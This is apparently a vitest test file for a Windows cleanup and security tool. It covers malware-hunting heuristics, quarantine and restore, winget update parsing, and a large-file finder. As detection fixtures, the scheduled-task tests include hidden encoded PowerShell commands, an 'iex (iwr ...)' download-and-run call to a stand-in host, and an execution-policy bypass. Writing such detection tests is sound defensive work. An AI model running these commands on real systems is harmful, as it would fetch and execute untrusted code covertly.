/**
 * Threat hunt (what counts as hiding malware, quarantine and putting files
 * back), app updates via winget (table parsing, only listed ids) and the
 * big-files finder. Everything runs in temp folders.
 */
import { execFileSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import * as path from 'node:path';
import { afterAll, describe, expect, it } from 'vitest';
import { AppUpdates, DryRunUpdater, findBigFiles, parseWingetUpgrade } from '../src/main/optimize/extras';
import { HuntService, type Inspector, type RawTask, candidateFor, defaultHuntRoots, nameTricks, powershellInspector, scoreFile, scoreTask } from '../src/main/security/hunt';

const dir = mkdtempSync(path.join(tmpdir(), 'deism-hx-'));
afterAll(() => rmSync(dir, { recursive: true, force: true }));
const put = (rel: string, body = 'MZ test bytes') => {
  const p = path.join(dir, rel);
  mkdirSync(path.dirname(p), { recursive: true });
  writeFileSync(p, body);
  return p;
};

describe('what looks like hiding malware', () => {
  it('spots fake file types and hidden direction characters', () => {
    expect(nameTricks('invoice.pdf.exe')[0]).toMatch(/named like a \.pdf file, but it's a \.exe/);
    expect(nameTricks('photo.jpg          .scr')).toHaveLength(2);
    expect(nameTricks('report\u202Efdp.exe').some((r) => /direction character/.test(r))).toBe(true);
    expect(nameTricks('setup.exe')).toEqual([]);
    expect(nameTricks('archive.tar.gz')).toEqual([]);
  });

  const roaming = { kind: 'appdata' as const, label: 'AppData (Roaming)', dir: 'C:\\R', depth: 2 };
  it('only programs in odd places, startup scripts or name tricks become candidates', () => {
    expect(candidateFor(roaming, 'C:\\R\\svchost.exe', 0, 10, 0)).toMatchObject({ oddLocation: true });
    expect(candidateFor(roaming, 'C:\\R\\Discord\\app.exe', 1, 10, 0)).toMatchObject({ oddLocation: false, startup: false });
    expect(candidateFor(roaming, 'C:\\R\\Discord\\lib.dll', 1, 10, 0)).toBeNull();
    expect(candidateFor(roaming, 'C:\\R\\notes.txt', 0, 10, 0)).toBeNull();
    const startup = { kind: 'startup' as const, label: 'Startup folder', dir: 'C:\\S', depth: 0 };
    expect(candidateFor(startup, 'C:\\S\\x.vbs', 0, 10, 0)).toMatchObject({ startup: true });
    expect(candidateFor(startup, 'C:\\S\\Discord.lnk', 0, 10, 0)).toBeNull(); // shortcuts: deep check
    const dl = { kind: 'downloads' as const, label: 'Downloads', dir: 'C:\\D', depth: 1 };
    expect(candidateFor(dl, 'C:\\D\\steam_setup.exe', 0, 10, 0)).toBeNull();
    expect(candidateFor(dl, 'C:\\D\\invoice.pdf.exe', 0, 10, 0)).toMatchObject({ tricks: [expect.any(String)] });
  });

  it('scores by what Windows reports: signed programs in odd places are fine, hidden unsigned ones are not', () => {
    const odd = candidateFor(roaming, 'C:\\R\\upd.exe', 0, 10, Date.now())!;
    expect(scoreFile(odd, { p: odd.path, hidden: false, system: false, sig: 'Valid', signer: 'Zoom' })).toBeNull();
    expect(scoreFile(odd, { p: odd.path, hidden: false, system: false, sig: 'NotSigned', signer: '' })).toMatchObject({ severity: 'medium', signature: 'unsigned' });
    expect(scoreFile(odd, { p: odd.path, hidden: false, system: false, sig: 'HashMismatch', signer: '' })!.severity).toBe('high');
    const deep = candidateFor(roaming, 'C:\\R\\Vendor\\helper.exe', 1, 10, 0)!;
    expect(scoreFile(deep, { p: deep.path, hidden: false, system: false, sig: '', signer: '' })).toBeNull();
    const hidden = scoreFile(deep, { p: deep.path, hidden: true, system: false, sig: 'NotSigned', signer: '' })!;
    expect(hidden.severity).toBe('high');
    expect(hidden.reasons.join(' ')).toMatch(/Hidden/);
    expect(scoreFile(deep, { p: deep.path, hidden: true, system: false, sig: 'Valid', signer: 'NVIDIA' })).toBeNull();
    expect(hidden.reasons).not.toContain('Appeared or changed in the last 7 days'); // mtime 0
    expect(scoreFile(odd, { p: odd.path, hidden: false, system: false, sig: 'NotSigned', signer: '' })!.reasons).toContain('Appeared or changed in the last 7 days');
  });

  const task = (o: Partial<RawTask>): RawTask => ({ name: 'T', folder: '\\', exe: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', args: '', sig: '', signer: '', exists: true, ...o });
  it('flags tasks that run encoded, downloaded or hidden commands', () => {
    expect(scoreTask(task({ args: '-NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA' }))!).toMatchObject({ severity: 'high' });
    expect(scoreTask(task({ args: "-c iex (iwr 'http://x.example/a.ps1')" }))!.severity).toBe('high');
    const hiddenOnly = scoreTask(task({ name: 'Spicetify Auto Apply', args: '-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "C:\\Windows\\System32\\SpicetifyAutoApply.ps1"' }))!;
    expect(hiddenOnly.severity).toBe('medium');
    expect(hiddenOnly.path).toBe('C:\\Windows\\System32\\SpicetifyAutoApply.ps1'); // the script, not powershell.exe
    expect(hiddenOnly.reasons).toEqual(['Runs powershell.exe with its window hidden', "Skips PowerShell's script safety setting"]);
    expect(scoreTask(task({ folder: '\\Microsoft\\Windows\\X\\', args: '-WindowStyle Hidden -File C:\\Windows\\a.ps1' }))).toBeNull();
    expect(scoreTask(task({ folder: '\\Microsoft\\Windows\\X\\', args: '-enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA' }))!.severity).toBe('high');
    expect(scoreTask(task({ exe: 'C:\\Users\\a\\AppData\\Roaming\\x\\run.exe', sig: 'NotSigned' }))!.severity).toBe('medium');
    expect(scoreTask(task({ exe: 'C:\\Users\\a\\AppData\\Local\\Discord\\Update.exe', sig: 'Valid' }))).toBeNull();
    expect(scoreTask(task({ exe: 'C:\\Program Files\\Vendor\\tool.exe' }))).toBeNull();
  });
});

describe('a hunt over a fixture folder, with quarantine', () => {
  const root = path.join(dir, 'pc');
  const files = {
    odd: put('pc/Roaming/svchost.exe'),
    vendor: put('pc/Roaming/Vendor/app.exe'),
    hidden: put('pc/Local/Cache/hid.exe'),
    trick: put('pc/Downloads/invoice.pdf.exe'),
    movie: put('pc/Downloads/movie.mp4'),
    startup: put('pc/Startup/run.vbs', 'WScript.Echo 1'),
    signed: put('pc/Temp/signedtool.exe'),
  };
  const seen: { p: string; s: boolean }[] = [];
  const fake: Inspector = async (list, tasks) => {
    seen.push(...list);
    expect(tasks).toBe(false);
    return {
      files: list.map(({ p }) => ({ p, hidden: p.endsWith('hid.exe'), system: false, sig: p.endsWith('signedtool.exe') ? 'Valid' : 'NotSigned', signer: p.endsWith('signedtool.exe') ? 'Good Co' : '' })),
      tasks: [],
    };
  };
  const svc = new HuntService({ roots: defaultHuntRoots({}, root), inspector: fake, tasks: false, quarantineDir: path.join(dir, 'q'), dryRun: true, skip: [] });

  it('finds the disguised, hidden, odd and startup files and nothing else', async () => {
    const s = await svc.start();
    expect(s.running).toBe(false);
    expect(s.error).toBeNull();
    expect(s.findings.map((f) => path.basename(f.path)).sort()).toEqual(['hid.exe', 'invoice.pdf.exe', 'run.vbs', 'svchost.exe']);
    expect(s.findings.slice(0, 2).every((f) => f.severity === 'high')).toBe(true); // sorted by severity
    expect(seen.find((x) => x.p === files.vendor)).toMatchObject({ s: false }); // deep program: attributes only
    expect(seen.find((x) => x.p === files.odd)).toMatchObject({ s: true });
    expect(seen.some((x) => x.p === files.movie)).toBe(false);
  });

  it('quarantine moves the file out (renamed so it cannot run) and puts it back', async () => {
    const f = svc.state().findings.find((x) => x.path === files.odd)!;
    const item = await svc.quarantine(f.id);
    expect(existsSync(files.odd)).toBe(false);
    expect(existsSync(path.join(dir, 'q', item.id, 'file.quarantined'))).toBe(true);
    expect(svc.state().findings.some((x) => x.id === f.id)).toBe(false);
    expect((await svc.quarantined()).map((q) => q.originalPath)).toEqual([files.odd]);
    await svc.restore(item.id);
    expect(readFileSync(files.odd, 'utf8')).toBe('MZ test bytes');
    expect(await svc.quarantined()).toEqual([]);
  });

  it('delete for good, refuses tasks, unknown ids and a restore over an existing file', async () => {
    await svc.start();
    const f = svc.state().findings.find((x) => x.path === files.startup)!;
    const item = await svc.quarantine(f.id);
    writeFileSync(files.startup, 'new file with the same name');
    await expect(svc.restore(item.id)).rejects.toThrow(/already back/);
    await svc.purge(item.id);
    expect(await svc.quarantined()).toEqual([]);
    await expect(svc.quarantine('0123456789abcdef')).rejects.toThrow(/no longer in the list/);
    await expect(svc.restore('0123456789abcdef')).rejects.toThrow(/no longer in quarantine/);
  });

  it.runIf(process.platform === 'win32')('the real PowerShell inspector reads hidden flags and signatures (read-only)', async () => {
    const p = put('real/hidden-tool.exe');
    execFileSync('attrib.exe', ['+h', p]);
    const r = await powershellInspector([{ p, s: false }, { p: path.join(dir, 'real', 'missing.exe'), s: true }], false);
    expect(r.files).toHaveLength(1);
    expect(r.files[0]).toMatchObject({ p, hidden: true, system: false });
    expect(['NotSigned', 'UnknownError', 'NotSupportedFileFormat']).toContain(r.files[0]!.sig);
    execFileSync('attrib.exe', ['-h', p]);
  }, 60_000);
});

describe('app updates (winget)', () => {
  const REAL = [
    '   - \r   \\ \r',
    'Name                                Id                                 Version          Available        Source',
    '----------------------------------------------------------------------------------------------------------------',
    'OBS Studio                          OBSProject.OBSStudio               32.1.2           33.0.3           winget',
    'Python Launcher                     Python.Launcher                    < 3.14.7         3.15.2           winget',
    'WinRAR 7.13 (64-bit)                RARLab.WinRAR                      7.13.0           7.23.0           winget',
    '3 upgrades available.',
    '1 package(s) have version numbers that cannot be determined. Use --include-unknown to see all results.',
  ].join('\r\n');

  it('reads the table, including odd versions, and stops at the footer', () => {
    expect(parseWingetUpgrade(REAL)).toEqual([
      { name: 'OBS Studio', id: 'OBSProject.OBSStudio', current: '32.1.2', available: '33.0.3', source: 'winget' },
      { name: 'Python Launcher', id: 'Python.Launcher', current: '< 3.14.7', available: '3.15.2', source: 'winget' },
      { name: 'WinRAR 7.13 (64-bit)', id: 'RARLab.WinRAR', current: '7.13.0', available: '7.23.0', source: 'winget' },
    ]);
    expect(parseWingetUpgrade('No installed package found matching input criteria.')).toEqual([]);
  });

  it('works with translated headers', () => {
    const de = 'Name        ID                 Version  Verfügbar  Quelle\n-----------------------------------------------------------\nOBS Studio  OBSProject.OBSStudio 32.1.2   33.0.3     winget\n';
    expect(parseWingetUpgrade(de)).toHaveLength(1);
  });

  it('only updates ids winget listed', async () => {
    const backend = new DryRunUpdater();
    const apps = new AppUpdates(backend);
    await expect(apps.upgrade('Example.Player')).rejects.toThrow(/no longer in the update list/);
    expect((await apps.list()).map((a) => a.id)).toEqual(['Example.Player', 'Example.Chat']);
    expect((await apps.upgrade('Example.Player')).map((a) => a.id)).toEqual(['Example.Chat']);
    expect(backend.upgraded).toEqual(['Example.Player']);
  });
});

describe('big files', () => {
  it('lists the largest files first, above the size limit, without following links', async () => {
    put('big/a.bin', 'x'.repeat(5000));
    put('big/sub/b.mkv', 'x'.repeat(9000));
    put('big/small.txt', 'x'.repeat(10));
    put('big/node_modules/c.bin', 'x'.repeat(20000));
    const r = await findBigFiles([{ label: 'Test', dir: path.join(dir, 'big') }], { minBytes: 1000 });
    expect(r.files.map((f) => f.name)).toEqual(['b.mkv', 'a.bin']);
    expect(r.files[0]).toMatchObject({ folder: 'Test', sizeBytes: 9000 });
    expect(r.files[0]!.id).toMatch(/^[0-9a-f]{16}$/);
  });
});
